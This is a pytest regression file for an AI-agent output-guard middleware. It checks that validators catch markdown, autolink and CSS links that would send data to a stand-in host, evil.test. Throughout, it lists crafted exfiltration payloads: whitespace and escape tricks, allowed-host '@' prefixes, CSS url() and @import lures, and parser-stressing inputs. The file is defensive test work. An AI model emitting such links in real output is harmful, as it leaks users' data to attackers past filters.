"""Regressions for the round-2 middleware detection review: markdown destinations and CSS
url() values cut short at whitespace (or escapes) that a renderer keeps."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import (
    BlocklistLinkValidator,
    ExfilLinkValidator,
    OutputGuard,
    _linked_urls,
    _md_images,
)
from agentsec.middleware.validators.base import redact_hmac, redact_key
from tests.timing import cpu_budget

_KEY = b"t" * 32  # test fingerprint_key: violation details name the host only as host_hmac

# A renderer keeps all of these whole: a pointy destination may hold spaces, a bare one ends
# only at an ASCII space or control, and a backslash escape is decoded, not an end.
_DEFAULT = [
    "![chart](< //evil.test/p.png?d=S1>)",
    "![chart](<\u3000//evil.test/p.png?d=S1>)",
    "![chart](<\u00a0//evil.test/p.png?d=S1>)",
    "![c][r]\n\n[r]: < //evil.test/p.png?d=S1>",
    "[docs](https://\u00a0@evil.test/?d=S1)",
    "[docs](<https:// @evil.test/?d=S1>)",
    "[docs][r]\n\n[r]: <https:// @evil.test/?d=S1>",
    "![c](https\\://evil.test/p.png?d=S1)",
    "[docs](https\\://evil.test/?d=S1)",
    "![c][r]\n\n[r]: https\\://evil.test/p.png?d=S1",
    # Autolinks and bare URLs end only at an ASCII space or control too.
    "<https:// @evil.test/?d=S1>",
    "<https://　@evil.test/?d=S1>",
    "https:// @evil.test/?d=S1",
    "https://　@evil.test/?d=S1",
]

# Cut at a bracket (so reads stay linear), these must not read as the host-less "https:".
# The host stays unread, so ExfilLinkValidator refuses them and the blocklist cannot match.
_CUT = [
    "[docs](https:[@evil.test/?d=S1)",
    "[docs](https:\\[@evil.test/?d=S1)",
    "![c](https:]@evil.test/p.png?d=S1)",
]

# Each reads as docs.example.com to a validator that stops early; the renderer goes to evil.test.
_ALLOWED_HOST = [
    "![c](https://docs.example.com\u00a0@evil.test/p.png?d=S1)",
    "![c](<https://docs.example.com @evil.test/p.png?d=S1>)",
    "![c](https://docs.example.com>@evil.test/p.png?d=S1)",
    "![c](<https://docs.example.com\\>@evil.test/p.png?d=S1>)",
    "![c](https://docs.example.com\\@evil.test/p.png?d=S1)",
    "![c](https://docs.example.com\\)@evil.test/p.png?d=S1)",
    "[d](https://docs.example.com\u00a0@evil.test/?d=S1)",
    "[d][r]\n\n[r]: https://docs.example.com\u00a0@evil.test/?d=S1",
    "<https://docs.example.com\u00a0@evil.test/?d=S1>",
    "<https://docs.example.com\u3000@evil.test/?d=S1>",
    "https://docs.example.com\u00a0@evil.test/?d=S1",
    "www.example.com\u3000@evil.test/?d=S1",
    # A bare destination holds balanced parentheses (up to 32 deep).
    "![c](https://docs.example.com:(a)@evil.test/p.png?d=S1)",
    "[d](https://docs.example.com:(a)@evil.test/?d=S1)",
    "[d](https:docs.example.com:(a)@evil.test/?d=S1)",
    "[d](https://docs.example.com:" + "(" * 32 + "a" + ")" * 32 + "@evil.test/?d=S1)",
    # An escaped quote, parenthesis or space is part of a CSS string or url(), not its end.
    "<style>p{background:url('//docs.example.com\\'@evil.test/x.png?d=S1')}</style>",
    "<style>p{background:url('//docs.example.com\\27@evil.test/x.png?d=S1')}</style>",
    "<style>p{background:url(//docs.example.com\\29@evil.test/x.png?d=S1)}</style>",
    "<style>p{background:url(//docs.example.com\\ @evil.test/x.png?d=S1)}</style>",
    '<style>p{background:image-set("//docs.example.com\'@evil.test/x.png" 1x)}</style>',
    '<style>p{background:image-set("//docs.example.com\\"@evil.test/x.png" 1x)}</style>',
    '<style>@import "//docs.example.com\'@evil.test/x.css";</style>',
]


def test_parenthesis_holding_a_bracket_is_not_read_as_an_allowed_prefix():
    # The pair cannot be read whole (reads stop at brackets to stay linear), so the read is
    # cut at the bracket and the host is unreadable: refused, not judged as docs.example.com.
    text = "[d](https:docs.example.com:(a[b)@evil.test/?d=S1)"
    assert ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(text)


_CSS = [
    "<div style=\"background:url(' //evil.test/x.png?d=S1')\">hi</div>",
    '<div style="background:url(&quot; //evil.test/x.png?d=S1&quot;)">hi</div>',
    "<style>p{background:url('\\9//evil.test/x.png?d=S1')}</style>",
    '<style>p{background:url("\t//evil.test/x.png?d=S1")}</style>',
    '<style>p{background:url("//evil.test/x.png?d=S1',
    '<style>@import"//evil.test/x.css?d=S1";</style>',
]


@pytest.mark.parametrize("text", _DEFAULT + _CSS)
def test_whitespace_or_escape_does_not_cut_the_url_short(text):
    out = OutputGuard.default().process(text)
    assert any(v.validator == "exfil_link" for v in out.violations)
    assert "S1" not in out.text


@pytest.mark.parametrize("text", _CUT)
def test_destination_cut_at_a_bracket_is_not_host_less(text):
    out = OutputGuard.default().process(text)
    assert any(v.validator == "exfil_link" for v in out.violations)
    assert "https:" not in out.text  # what is left is a relative link to the page's own host


@pytest.mark.parametrize("text", _ALLOWED_HOST)
def test_allowed_host_prefix_does_not_hide_the_real_host(text):
    v = ExfilLinkValidator(allowed_hosts=["docs.example.com"], fingerprint_key=_KEY)
    found = v.check(text)
    evil = {"host_hmac": redact_hmac(redact_key(_KEY), "evil.test")}
    # "www.example.com\u3000@evil.test" is two links, by client: both hosts are reported.
    first = {"host_hmac": redact_hmac(redact_key(_KEY), "www.example.com")}
    assert any(x.detail == evil for x in found), found
    assert all(x.detail in (evil, first) and "evil.test" not in x.message for x in found), found


def test_css_allowed_host_prefix_does_not_hide_the_real_host():
    css = "<div style='background:url(//docs.example.com\u00a0@evil.test/x.png)'>"
    assert ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(css)


@pytest.mark.parametrize("text", _DEFAULT + _ALLOWED_HOST + _CSS + ["[d](https://(x)@evil.test/)"])
def test_blocklist_sees_the_whole_url(text):
    class Blocklist:
        def excepted(self, host):
            return False

        def match_domain(self, host):
            return ["hit"] if host == "evil.test" else []

        def match_ip(self, ip):
            return []

        def record(self, hit, host, ip):
            return {}

    assert BlocklistLinkValidator(Blocklist()).check(text)


@pytest.mark.parametrize(
    "text",
    ["![x](<https://docs.example.com/a b.png>)", "![x](https://docs.example.com/a\\_b.png)",
     "[docs](<https://docs.example.com/a (b)>)", "<div style=\"background:url('/a b.png')\">",
     "[w](https://docs.example.com/wiki/Foo_(bar))", "(see [docs](https://docs.example.com))",
     "[a](https://docs.example.com)[b](https://docs.example.com/(x)/y)",
     "<style>p{background:url('/a\\'b.png')}</style>", "see https://docs.example.com/a　next"],
)  # fmt: skip
def test_allowed_urls_with_spaces_or_escapes_stay_allowed(text):
    assert not ExfilLinkValidator(allowed_hosts=["docs.example.com"]).check(text)


@pytest.mark.parametrize(
    "text",
    ["![x](<" + "](<" * 50_000, "![x](a" + "\\](a" * 50_000, "![x](//a" + "\\/](x\\//" * 30_000,
     "![x](<" + "\\<" * 100_000, "![x](" + "(a" * 50_000, "![x](//a" + "(" * 100_000,
     "![x](" + "(a)" * 50_000 + "](" * 20_000, "https://a" + "(b" * 50_000],
    ids=["pointy-run", "escaped-closers", "escaped-slashes", "escaped-openers", "open-parens",
         "open-parens-authority", "balanced-parens", "bare-url-parens"],
)  # fmt: skip
def test_destination_reads_stay_linear(text):
    with cpu_budget(5.0):
        _md_images(text)
        _linked_urls(text)
        # linear runs take ~1s on a slow CI runner; a quadratic read of these inputs takes minutes
